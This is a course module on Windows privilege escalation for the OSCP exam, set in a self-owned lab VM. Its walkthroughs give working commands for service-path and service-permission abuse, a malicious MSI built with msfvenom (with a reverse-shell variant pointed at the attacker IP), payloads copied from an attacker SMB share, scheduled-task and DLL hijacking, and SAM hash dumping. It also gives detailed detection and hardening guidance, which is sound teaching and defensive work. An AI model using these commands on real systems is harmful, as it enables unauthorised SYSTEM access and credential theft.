# Windows Privilege Escalation

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 13 · Level 200 (OSCP)

> Official description: *Identify and exploit misconfigurations and vulnerabilities in Windows systems
> to gain admin-level access and more control within a network security framework.*

Modules 06-12 got you a **foothold**: a web shell, a client-side callback, a cracked password, a reused
credential. On Windows that foothold almost never lands you as `NT AUTHORITY\SYSTEM`. It lands you as a
low-privilege user — `IIS APPPOOL\DefaultAppPool`, a service account, a helpdesk login, a standard
domain user — with just enough access to read a few directories and run a few programs. Privilege
escalation is the bridge from *"I can run code as this user"* to *"I can run code as SYSTEM"*, and on the
OSCP exam every standalone Windows box is graded on exactly that bridge: initial access (the foothold)
and privilege escalation (this module).

The mental model for this module is simple and it never changes: **escalation is enumeration plus a
misconfiguration.** You almost never exploit a memory-corruption bug in the kernel on the exam. You find
something an administrator set up wrong — a service whose binary you can overwrite, a scheduled task that
runs your script as SYSTEM, a privilege your service account was granted that lets you impersonate the
system, a password left in a registry value or a backup of the SAM database — and you turn that mistake
into code execution as a higher-privileged principal. Ninety percent of the work is *looking properly*;
the exploit itself is usually three or four commands. So this module spends its first third on
**enumeration** — manual and with winPEAS — and the rest on the handful of misconfiguration classes that
turn up again and again: **service misconfigurations** (unquoted paths, weak service permissions, weak
binary file permissions), **`AlwaysInstallElevated`**, **scheduled tasks**, **token / privilege abuse**
(the `SeImpersonate` "potato" family), **credential harvesting** (registry, the SAM database, stored
credentials), and **DLL hijacking**.

Everything here is practised **only on a local Windows VM you own**, deliberately misconfigured by a
setup script you run yourself (`lab/setup.ps1`). You never point any of this at a machine you do not
control. Where a technique depends on a specific Windows build and may not fire on every learner's VM —
the potato family is the honest example — this module tells you so and gives you the verifiable
substitute: proving you *hold the primitive* even when the public exploit of the week does not detonate.

## Learning objectives

By the end of this module you should be able to:

1. **Enumerate a Windows host for escalation paths** both by hand (`whoami /priv`, `whoami /groups`,
   `systeminfo`, service and ACL queries) and with **winPEAS**, and triage the output into a short,
   ranked list of real leads rather than noise.
2. **Identify and exploit service misconfigurations**: an **unquoted service path** with a writable
   intermediate directory, **weak service permissions** (`SERVICE_CHANGE_CONFIG`), and **weak service-
   binary file permissions** — naming the vulnerable service and escalating to SYSTEM in each case.
3. **Exploit `AlwaysInstallElevated`** by building and installing a malicious MSI, and **abuse a
   scheduled task** that runs a writable script as a privileged account.
4. **Explain and verify token/privilege abuse** — why `SeImpersonatePrivilege` (and `SeAssignPrimaryToken`,
   `SeBackup`, `SeRestore`) lead to SYSTEM, and how the **potato** family (PrintSpoofer, RoguePotato,
   GodPotato) turns impersonation into a SYSTEM token — including when it will and will not work.
5. **Harvest credentials locally**: autologon passwords in the registry, answer files and stored
   credentials, and the **SAM + SYSTEM hives** dumped offline with `impacket-secretsdump` to recover
   local account NT hashes.
6. **Exploit a DLL hijack** (search-order / missing-DLL) against a program running as a privileged
   account, and then **apply the matching detection and hardening** for every misconfiguration you
   abused.

## Background

### The Windows security principals you are climbing between

A process on Windows runs with an **access token** that carries its user SID, its group SIDs, its
**integrity level**, and its list of **privileges**. Escalation means obtaining a token with more
authority. The principals that matter for this module, from least to most powerful:

```
  Standard user (Medium IL)        your typical foothold: a normal login or service account
        |
  Administrators group member      can elevate, but UAC may keep a filtered (Medium) token
        |  (UAC bypass / "run as admin")
  High integrity admin
        |
  NT AUTHORITY\SYSTEM              the goal: total control of the local machine (TrustedInstaller is higher still)
```

Two things trip people up. First, **being in the Administrators group is not the same as being
elevated**: UAC hands an admin an unprivileged *filtered* token for normal work, and you must cross the
UAC boundary to use your admin rights (that is a distinct problem from this module's "I am not even an
admin"). Second, **SYSTEM is the real target, not "Administrator."** SYSTEM is the account services run
as; owning it owns the box. The service accounts you often land on (`LOCAL SERVICE`, `NETWORK SERVICE`,
IIS app-pool identities) are *low* privilege but frequently hold one dangerous privilege —
`SeImpersonatePrivilege` — which is a direct road to SYSTEM.

### Why misconfigurations, not exploits

A fully patched Windows box has very few remote-to-SYSTEM kernel bugs you can rely on, and the ones that
exist are version-pinned and noisy. What administrators *do* leave behind, constantly, are
configuration mistakes:

- a service installed with a path that the OS parses ambiguously;
- a service whose DACL lets ordinary users rewrite its configuration;
- a program directory that `Authenticated Users` can write to;
- a group policy that lets any user install MSIs as SYSTEM;
- a scheduled task that runs a script from a world-writable folder;
- a service account left holding `SeImpersonatePrivilege`;
- a password typed into an answer file, an autologon registry value, or a forgotten hive backup.

Each is a *local* condition: you already run code on the box, and you are asking "what here runs — or
can be made to run — as someone more powerful than me, and can I influence what it runs?" That question
is the whole module.

### The enumeration surface, at a glance

```
  WHO AM I?              whoami /all  -> user SID, group SIDs, integrity level, PRIVILEGES
  WHAT RUNS PRIVILEGED?  services (sc / Get-Service), scheduled tasks, startup items
  WHAT CAN I WRITE?      ACLs on service binaries, service config DACLs, PATH dirs, task scripts
  WHAT IS LYING AROUND?  registry (Winlogon, PuTTY, VNC), answer files, hive backups, history files
  WHAT IS THE BOX?       systeminfo -> OS build + hotfixes (for the rare kernel-exploit route)
```

winPEAS automates almost all of this and colour-codes the hits; the skill the exam actually tests is
reading its output and knowing which red line is a real path. You will always cross-check winPEAS by
hand, because a single tool both misses things and cries wolf.

### Services: the most common escalation surface

A Windows service has three things an attacker cares about: the **account it runs as** (frequently
`LocalSystem` = SYSTEM), the **binary path** it launches, and the **DACL** controlling who may query,
start, stop and *reconfigure* it. Three independent mistakes each give SYSTEM:

**Unquoted service path.** If a service's `ImagePath` contains spaces and is **not quoted** —
`C:\Program Files\Vuln Updater\updater service\update.exe` — the Service Control Manager, following the
Windows `CreateProcess` search rules, tries each whitespace-delimited prefix with `.exe` appended:

```
  C:\Program.exe
  C:\Program Files\Vuln.exe
  C:\Program Files\Vuln Updater\updater.exe
  C:\Program Files\Vuln Updater\updater service\update.exe   <- the intended binary
```

If you can **write** a file to any earlier candidate (most usefully `C:\Program Files\Vuln Updater\updater.exe`
when that directory is writable) and you can **restart the service**, the SCM launches *your* binary as
the service account. The win needs both: a writable interception point **and** the ability to trigger a
restart (a service you can start/stop, or a reboot for an auto-start service).

**Weak service permissions.** If the service's DACL grants ordinary users `SERVICE_CHANGE_CONFIG`
(`DC`), you do not even need to touch a file — you simply rewrite where the service points:

```
  sc config <svc> binPath= "C:\Windows\System32\cmd.exe /c <your command>"
  sc stop <svc> ; sc start <svc>     # runs your command as the service account (SYSTEM)
```

**Weak binary file permissions.** If the service runs as SYSTEM but `Authenticated Users` can overwrite
the `.exe` on disk, you replace the binary with your payload and restart. Same result, a different
misconfigured ACL.

`accesschk.exe` (Sysinternals) and winPEAS both flag all three; `PowerUp.ps1`'s `Invoke-AllChecks` finds
them too and will even write the exploit for you.

### AlwaysInstallElevated

Two registry policy values —

```
  HKLM\Software\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated = 1
  HKCU\Software\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated = 1
```

— when **both** are `1`, tell the Windows Installer to run *any* `.msi` with SYSTEM privileges, even when
launched by a standard user. It exists so admins can let users self-install approved software; it is a
direct SYSTEM grant to anyone who can craft an MSI. You build one with `msfvenom` and run
`msiexec /quiet /qn /i evil.msi`.

### Scheduled tasks

A scheduled task records the **principal** it runs as and the **action** (a program or script path). Two
abuses: the task runs a **script or binary you can modify** (weak ACL on the target file), or the task's
action resolves through a **writable directory**. If the task runs as SYSTEM or an administrator and
fires on a schedule (or an event you can trigger), editing its target file is code execution as that
principal. `schtasks /query /fo LIST /v` and winPEAS enumerate tasks and their run-as accounts.

### Token and privilege abuse: the potato family

Some privileges are escalation primitives on their own. The headline one is **`SeImpersonatePrivilege`**:
it lets a process impersonate the security context of a client that connects to it. Service accounts
(`LOCAL SERVICE`, `NETWORK SERVICE`, IIS app-pool identities, many SQL/service contexts) hold it by
default — which is why a web shell running in an app pool is so often one step from SYSTEM.

The **potato** technique turns that privilege into a SYSTEM token:

```
  1. Coerce a SYSTEM-level service to authenticate/connect to a listener you control
     (classic: the RPC/DCOM activation service; PrintSpoofer: the print spooler's named pipe).
  2. When SYSTEM connects, use SeImpersonate to impersonate that incoming token.
  3. Spawn a new process (cmd.exe / your payload) under the impersonated SYSTEM token.
```

The family members differ only in *how* they coerce SYSTEM to connect:

| Tool          | Coercion vector                                   | Notes |
|---------------|---------------------------------------------------|-------|
| PrintSpoofer  | Print Spooler named pipe (local)                  | Reliable when Spooler runs and the pipe is reachable |
| RoguePotato   | DCOM/OXID resolver redirected to your RPC relay   | Needs a port (often 135 outbound to a relay) |
| GodPotato     | DCOM activation via a crafted CLSID               | Broad Windows 8–11 / Server 2012–2022 coverage |

**Honesty about reliability.** These are the single most version-sensitive techniques in the module.
Microsoft has repeatedly narrowed the coercion surface; whether a given potato fires depends on the exact
build, which services are running, and local hardening. On the OSCP and in the field the exam-safe skill
is: **(1)** recognise from `whoami /priv` that you hold `SeImpersonatePrivilege` (or `SeAssignPrimaryToken`,
or the backup pair `SeBackupPrivilege`/`SeRestorePrivilege`, which let you read the SAM/registry directly),
**(2)** know that this is a SYSTEM path, and **(3)** try the current potato tools in order. The lab has
you *verify the privilege is present* as the guaranteed success condition, then attempt PrintSpoofer and
GodPotato and record which (if any) fires on your build — that record is itself the learning outcome.

### DLL hijacking

When a program loads a DLL by name (`LoadLibrary("foo.dll")`) rather than by full path, Windows searches
an ordered list of directories. With default *safe DLL search mode* the order is roughly:

```
  1. the directory the application was loaded from     <- plant here if it is writable
  2. the system directory (C:\Windows\System32)
  3. the 16-bit system directory
  4. the Windows directory
  5. the current working directory
  6. the directories in the PATH environment variable  <- or plant in a writable PATH dir, earlier than the real one
```

Two practical variants: a **missing DLL** — the program requests a DLL that does not exist in any
searched location, so your DLL in the application's (writable) directory is loaded with no competition;
and **search-order hijacking** — a legitimate DLL exists later in the order, but you place yours in a
directory searched *earlier* that you can write to. If the hijacked program runs as a privileged account
(a service, or a scheduled task running as SYSTEM), your DLL's `DllMain` executes with that account's
rights. `Process Monitor` (procmon) with a `NAME NOT FOUND` + `.dll` filter is how you find the missing
loads; the malicious DLL is a few lines compiled with `x86_64-w64-mingw32-gcc` on Kali.

## Technique walkthroughs

> In every walkthrough below, `student` is your low-privilege foothold user and `192.168.56.10` is your
> Kali attacker. Replace the IP with your own. Each payload is an **inert marker**: it drops a proof file
> under `C:\Users\Public\` recording `whoami`, so you can prove the context it ran in without any real
> malware. The single protected objective is `C:\PrivEsc\flag.txt`, readable only by SYSTEM /
> Administrators.

### 1. Enumerate — by hand, then winPEAS

Start with the three questions that cost nothing:

```cmd
whoami /all
:: user SID, group memberships, integrity level, and the PRIVILEGES table.
:: Scan the privileges for: SeImpersonatePrivilege, SeAssignPrimaryTokenPrivilege,
:: SeBackupPrivilege, SeRestorePrivilege, SeDebugPrivilege, SeTakeOwnershipPrivilege, SeLoadDriver.

systeminfo
:: OS name + build + installed hotfixes. Note the build for the rare kernel-exploit route.

net user %USERNAME%          :: your groups
net localgroup administrators
```

Now the service and ACL surface:

```cmd
:: all services with their binary paths; grep for unquoted paths with spaces
wmic service get Name,DisplayName,PathName,StartMode | findstr /i /v "C:\Windows\\"

:: services you can reconfigure or whose binaries you can write (Sysinternals accesschk)
accesschk.exe /accepteula -uwcqv %USERNAME% *          :: services you can modify
accesschk.exe /accepteula -quv "C:\Program Files"      :: writable dirs under Program Files
```

Then winPEAS to sweep everything at once (run it, then read it):

```cmd
:: copy winPEASx64.exe to the box (SMB/HTTP) and run it; tee to a file to read later
winPEASx64.exe > C:\Users\Public\winpeas.txt
:: RED/YELLOW highlights = likely wins. Cross-check EVERY one by hand before you trust it.
```

Expected: winPEAS flags the unquoted path, the modifiable service(s), the `AlwaysInstallElevated`
policy, the autologon password in the Winlogon registry key, the readable hive backup, and your
privileges. Triage into a ranked list; the fastest reliable win first.

### 2. Unquoted service path -> SYSTEM

Confirm the finding, find a writable interception point, plant, and restart:

```cmd
:: 1. confirm the path is unquoted and has spaces
sc qc VulnUpdater
:: BINARY_PATH_NAME : C:\Program Files\Vuln Updater\updater service\update.exe   (no quotes)

:: 2. which candidate directory can you write to?
accesschk.exe /accepteula -dqv "C:\Program Files\Vuln Updater"
:: -> student has write (M). Interception file: C:\Program Files\Vuln Updater\updater.exe
```

Build an inert service payload on Kali (a service-safe binary; a plain reverse shell exits too fast for
the SCM, so use a marker or an `-f exe-service` payload), copy it to the interception path, and restart:

```cmd
copy \\192.168.56.10\share\updater.exe "C:\Program Files\Vuln Updater\updater.exe"
sc stop VulnUpdater & sc start VulnUpdater
:: SCM launches C:\Program Files\Vuln Updater\updater.exe as LocalSystem.
type C:\Users\Public\proof_unquoted.txt    :: your payload wrote "nt authority\system"
type C:\PrivEsc\flag.txt                    :: now readable
```

The two preconditions were a **writable earlier candidate** and the **ability to restart**; `sc` can
restart here because the service DACL grants start/stop to users (if it did not, you would reboot for an
auto-start service).

### 3. Weak service permissions -> SYSTEM

No file write needed — you own the configuration:

```cmd
:: confirm you hold SERVICE_CHANGE_CONFIG on the service
accesschk.exe /accepteula -uwcqv %USERNAME% HealthMonitor
:: -> SERVICE_CHANGE_CONFIG, SERVICE_START, SERVICE_STOP

:: repoint the binary path at your command and restart
sc config HealthMonitor binPath= "C:\Windows\System32\cmd.exe /c net localgroup administrators student /add"
sc stop HealthMonitor & sc start HealthMonitor
net localgroup administrators     :: student is now a local admin -> elevate and read the flag
```

(You can also point `binPath=` at a copied marker/payload. Adding yourself to Administrators is a clean,
obvious proof; remember you then still cross the UAC boundary to *use* that admin token.)

### 4a. AlwaysInstallElevated -> SYSTEM via MSI

```cmd
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
:: both == 0x1  -> any MSI runs as SYSTEM
```

On Kali, build the MSI, serve it, then install it on the victim:

```bash
msfvenom -p windows/x64/exec CMD='net localgroup administrators student /add' -f msi -o evil.msi
# or a shell: -p windows/x64/shell_reverse_tcp LHOST=192.168.56.10 LPORT=4444 -f msi
```

```cmd
copy \\192.168.56.10\share\evil.msi C:\Users\Public\evil.msi
msiexec /quiet /qn /i C:\Users\Public\evil.msi
:: the installer runs your CMD as SYSTEM
```

### 4b. Writable scheduled-task script -> SYSTEM

```cmd
schtasks /query /tn SysMaintenance /fo LIST /v
:: Run As User: SYSTEM ; Task To Run: powershell -ep bypass -f C:\Scripts\maintenance.ps1
accesschk.exe /accepteula -quv "C:\Scripts\maintenance.ps1"   :: student has write (M)
```

Append an inert marker to the script and wait one cycle:

```powershell
Add-Content C:\Scripts\maintenance.ps1 '"ran as $(whoami)" | Out-File C:\Users\Public\proof_task.txt; net localgroup administrators student /add'
:: next time the task fires (every minute) it runs your line as SYSTEM
```

### 5. Credential harvesting

**Autologon password in the registry** (readable by everyone):

```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
:: DefaultUserName=svc_backup  DefaultPassword=<plaintext>  -> reuse it (runas / PtH / lateral)
```

Also sweep answer files and common stores:

```cmd
dir /s /b C:\Windows\Panther\unattend.xml C:\unattend.xml C:\Windows\Panther\Autounattend.xml 2>nul
:: unattend/sysprep answer files often hold an administrator password (plaintext or base64)
cmdkey /list                      :: saved runas credentials
```

**SAM + SYSTEM hives dumped offline.** If a backup of the registry hives is readable (here under
`C:\Backups\`), copy them to Kali and extract local NT hashes with Impacket — no cracking of the SAM ACL
needed:

```bash
# on Kali, with SAM and SYSTEM copied over
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
# -> Administrator:500:aad3b...:<NT hash>:::
#    labadmin:1001:aad3b...:<NT hash>:::
```

Recovered local-admin NT hashes feed straight into pass-the-hash and the Active Directory modules
(17-19). If you instead hold `SeBackupPrivilege`/`SeRestorePrivilege` live on the box, you can save the
hives yourself (`reg save HKLM\SAM`, `reg save HKLM\SYSTEM`) and dump them the same way.

### 6. DLL hijacking -> SYSTEM

A program running as SYSTEM (here launched by a scheduled task) loads `hijackme.dll` by name from its own
writable directory. Find the missing load, then plant your DLL:

```
  Procmon filter: Process Name is reporter.exe  AND  Result is NAME NOT FOUND  AND  Path ends with .dll
  -> reporter.exe searches C:\ReportTool\hijackme.dll and does not find it.
```

Build the DLL on Kali and drop it into the writable directory:

```bash
# hijack.c runs an inert marker + adds student to Administrators from DllMain (see lab/vuln-src/)
x86_64-w64-mingw32-gcc -shared -o hijackme.dll hijack.c
```

```cmd
copy \\192.168.56.10\share\hijackme.dll C:\ReportTool\hijackme.dll
:: next time reporter.exe runs (as SYSTEM via the task), DllMain executes as SYSTEM
type C:\Users\Public\proof_dll.txt
type C:\PrivEsc\flag.txt
```

## Tools reference

| Tool | Purpose | Key usage |
|------|---------|-----------|
| `whoami /all` | Your SID, groups, integrity level, **privileges** | first command on every box; read the PRIVILEGES table |
| `systeminfo` | OS build + installed hotfixes | `systeminfo` — for the kernel-exploit route and version-pinned tools |
| `sc` / `Get-Service` | Query / configure services | `sc qc <svc>`, `sc config <svc> binPath= "..."`, `sc stop/start` |
| `wmic service` | List services + paths for unquoted-path triage | `wmic service get Name,PathName,StartMode` |
| **accesschk.exe** (Sysinternals) | ACLs on services, files, directories | `accesschk -uwcqv <user> *`, `accesschk -dqv "<dir>"` |
| **winPEAS** (PEASS-ng) | Automated local-escalation enumeration | `winPEASx64.exe > out.txt` — pin the release, read every RED line |
| **PowerUp.ps1** (PowerSploit, archived) | Scripted misconfig checks + auto-exploit | `Invoke-AllChecks`; `Invoke-ServiceAbuse` |
| `schtasks` | Enumerate scheduled tasks + run-as | `schtasks /query /fo LIST /v` |
| `reg` / `reg save` | Query registry creds; save hives | `reg query "...\Winlogon" /v DefaultPassword`; `reg save HKLM\SAM sam` |
| `msfvenom` | Build MSI / service-safe payloads | `-f msi`, `-f exe-service` |
| `msiexec` | Install an MSI (AlwaysInstallElevated) | `msiexec /quiet /qn /i evil.msi` |
| **impacket-secretsdump** | Offline SAM/SYSTEM -> NT hashes | `impacket-secretsdump -sam SAM -system SYSTEM LOCAL` |
| **PrintSpoofer / GodPotato** | `SeImpersonate` -> SYSTEM token | `PrintSpoofer64.exe -i -c cmd`; `GodPotato -cmd "cmd /c ..."` |
| **Procmon** (Sysinternals) | Find missing-DLL loads | filter `Result is NAME NOT FOUND` + `.dll` |
| `x86_64-w64-mingw32-gcc` | Cross-compile the malicious DLL / exe on Kali | `-shared -o evil.dll evil.c` |

## Common pitfalls

- **Treating winPEAS output as gospel.** It both misses real paths (anything non-default) and highlights
  harmless things in red. Every lead gets a manual confirmation (`sc qc`, `accesschk`, `icacls`) before
  you build a payload.
- **A reverse-shell payload in a service slot.** The SCM expects a service binary that signals back
  within ~30 s; a plain reverse shell exits and the SCM reports failure (sometimes after your shell
  already fired — so check your listener before assuming it failed). Use `-f exe-service`, a marker, or
  a one-shot `cmd /c` command for service abuse.
- **Forgetting the restart precondition.** An unquoted-path or binary-overwrite win does nothing until
  the service restarts. Confirm you can start/stop it, or that it is auto-start and you can reboot.
- **Confusing "admin" with "elevated."** Adding yourself to Administrators still leaves you with a
  UAC-filtered Medium-integrity token in an interactive session; you must open an elevated context to
  use it. SYSTEM via a service/task/MSI avoids UAC entirely, which is usually cleaner.
- **Assuming a potato will fire.** They are build-sensitive. Verify the privilege, then try the tools; if
  none detonate on your patch level, that is a finding, not a failure — document it and move to another
  path.
- **32-bit vs 64-bit mismatch.** Run `winPEASx64` / `-f exe` / `mingw` for the architecture the target
  process actually is. A 32-bit DLL will not load into a 64-bit host.
- **Only checking `HKLM` for `AlwaysInstallElevated`.** It takes effect **only when both** HKLM and HKCU
  are `1`. Check both.

## Detection and mitigation

Every misconfiguration in this module has a concrete hardening step and a detectable signal. For the
blue-team outcome, the learner should be able to both *close* and *catch* each one.

**Service misconfigurations (unquoted paths, weak DACLs, weak binary ACLs)** — T1574.009, .010, .011;
T1543.003.
- *Fix:* **quote every service `ImagePath`** that contains spaces. Audit service DACLs so that `Users` /
  `Authenticated Users` hold no more than query/start/stop where even that is needed — never
  `SERVICE_CHANGE_CONFIG`. Set NTFS ACLs on service binary directories so non-admins cannot write.
  Install software only under `C:\Program Files*` with default ACLs.
- *Audit/detect:* `Get-CimInstance Win32_Service | ? PathName -notmatch '^"' | ? PathName -match ' '`
  finds unquoted paths; `accesschk -uwcqv "Authenticated Users" *` audits service perms; Windows
  **Security Event 7045** (new service installed) and **4697**, Sysmon **Event 13** (registry set of a
  service `ImagePath`), and service-config change events flag live tampering.

**AlwaysInstallElevated** — T1548.
- *Fix:* ensure both policy values are **absent or `0`**; enforce via Group Policy
  (*Windows Installer -> Always install with elevated privileges = Disabled*). There is almost no
  legitimate reason to enable it.
- *Audit/detect:* query both registry values across the fleet; alert on `msiexec` installing from user-
  writable paths (Sysmon **Event 1**, parent/child `msiexec -> cmd/powershell`).

**Scheduled tasks** — T1053.005.
- *Fix:* store task scripts and binaries only in locations non-admins cannot modify; run tasks as the
  least-privileged account that works, not SYSTEM. Review task XML ACLs.
- *Detect:* Security **Event 4698** (task created) / **4702** (updated); Sysmon **Event 11** (file
  modified) on task-target scripts; unexpected SYSTEM-context child processes from `taskeng`/`svchost`.

**Token / privilege abuse (potato family)** — T1134.001.
- *Fix:* **remove `SeImpersonatePrivilege` / `SeAssignPrimaryTokenPrivilege` from accounts that do not
  need it**; run web apps under tightly scoped **virtual/managed service accounts**; keep the host
  patched (each potato depends on an un-hardened coercion path); disable the **Print Spooler** where it
  is not needed. Audit `SeBackup`/`SeRestore` grants too.
- *Detect:* a *service/app-pool* account spawning `cmd.exe`/`powershell.exe` as a child is a strong
  signal (Sysmon **Event 1** parent-child anomaly); **Event 4624 Logon Type 9** (NewCredentials) and
  rapid local named-pipe/RPC connections around a SYSTEM spawn; Spooler named-pipe anomalies.

**Credential harvesting (registry, SAM, answer files, stored creds)** — T1552.002, T1552.001, T1003.002,
T1555.
- *Fix:* **never configure autologon** with a plaintext `DefaultPassword` (use LAPS / a managed account
  instead); **scrub `unattend.xml` / `sysprep` answer files** after imaging; never leave SAM/SYSTEM hive
  backups readable by non-admins; deploy **LAPS** so local-admin passwords are unique and rotated, which
  defangs pass-the-hash of a recovered local hash.
- *Detect:* access to `\Windows\System32\config\SAM` / `SYSTEM` or `reg save` of those hives (Sysmon
  **Event 1** on `reg.exe`/`esentutl`); reads of the Winlogon key by non-SYSTEM processes; **Credential
  Guard** to protect secrets in LSASS.

**DLL hijacking** — T1574.001.
- *Fix:* ensure application directories and any directory on a service's search path are **not writable
  by non-admins**; prefer **fully qualified `LoadLibrary` paths** and `SetDefaultDllDirectories` /
  `LOAD_LIBRARY_SAFE_...` in code; ship every DLL a program needs. Remove writable directories from the
  system `PATH`.
- *Detect:* Sysmon **Event 7** (image/DLL loaded) of a DLL from a user-writable or unusual path; a DLL
  loaded from the same folder as an executable that normally lives in `System32`; procmon-style
  `NAME NOT FOUND`-then-load sequences.

**Across the board:** enable **command-line process auditing** (Security **Event 4688** with command
line, or Sysmon Event 1) so the exploitation command itself is logged; deploy **Sysmon** with a tuned
config; apply **Attack Surface Reduction** rules; and run periodic automated misconfig audits
(`accesschk`, `PowerUp`, or a commercial equivalent) as a *defensive* control — the same enumeration the
attacker runs, run first by you.

## Key takeaways

- Windows privilege escalation is **enumeration + a misconfiguration**, not an exploit hunt. Spend your
  time looking; the escalation itself is a few commands.
- **`whoami /all` first, every time.** Privileges (`SeImpersonate`, backup/restore, debug) and group
  membership shape every decision that follows.
- **Services are the richest surface:** unquoted paths, weak config DACLs, and weak binary ACLs each lead
  to SYSTEM, and each needs the restart precondition satisfied.
- **`AlwaysInstallElevated` and writable scheduled-task scripts** are instant SYSTEM when present — check
  both registry hives; read the task's run-as account.
- **`SeImpersonatePrivilege` is a SYSTEM primitive.** The potato tools exploit it; they are
  build-sensitive, so verify the privilege, then try the tools, and record what fires.
- **Credentials lie around** in the registry (autologon), answer files, and readable hive backups —
  offline `secretsdump` turns a SAM/SYSTEM pair into NT hashes without touching the live ACL.
- **DLL hijacking** turns a writable directory on a privileged program's search path into SYSTEM code
  execution.
- For the defender: every one of these has a precise fix (quote paths, tighten DACLs, drop the policy,
  remove the privilege, scrub secrets, close the search path) and a precise signal (7045/4697, 4698,
  4688/Sysmon 1/7/11/13). Audit for the misconfig the way the attacker enumerates for it.

## Further reading

- MITRE ATT&CK: Hijack Execution Flow **T1574** (and .001 DLL Search-Order, .005 Installer File
  Permissions, .009 Unquoted Path, .010/.011 Services File/Registry Permissions); Abuse Elevation Control
  Mechanism **T1548**; Access Token Manipulation **T1134** (.001 Token Impersonation/Theft); Scheduled
  Task **T1053.005**; Create/Modify System Process: Windows Service **T1543.003**; Credentials in Registry
  **T1552.002**, in Files **T1552.001**; OS Credential Dumping: SAM **T1003.002**.
- Microsoft Docs: *Dynamic-Link Library Search Order*; *Access tokens*; *Privilege Constants
  (`SeImpersonatePrivilege` et al.)*; *Service security and access rights*; *AlwaysInstallElevated policy
  setting*; *Local Administrator Password Solution (LAPS)*; *Windows Credential Guard*.
- Sysinternals: `accesschk`, `Procmon`, and `Sysmon` documentation (and a vetted Sysmon config baseline).
- PEASS-ng (winPEAS/linPEAS) project README; PowerSploit `PowerUp.ps1` (archived) `Invoke-AllChecks`.
- `itm4n`, *PrintSpoofer / "Printer Bug"*; `antonioCoco`, *RoguePotato* and *GodPotato* project notes
  (read for the coercion mechanics and the build-coverage tables).
- Impacket `secretsdump.py` documentation (LOCAL mode against saved SAM/SYSTEM hives).
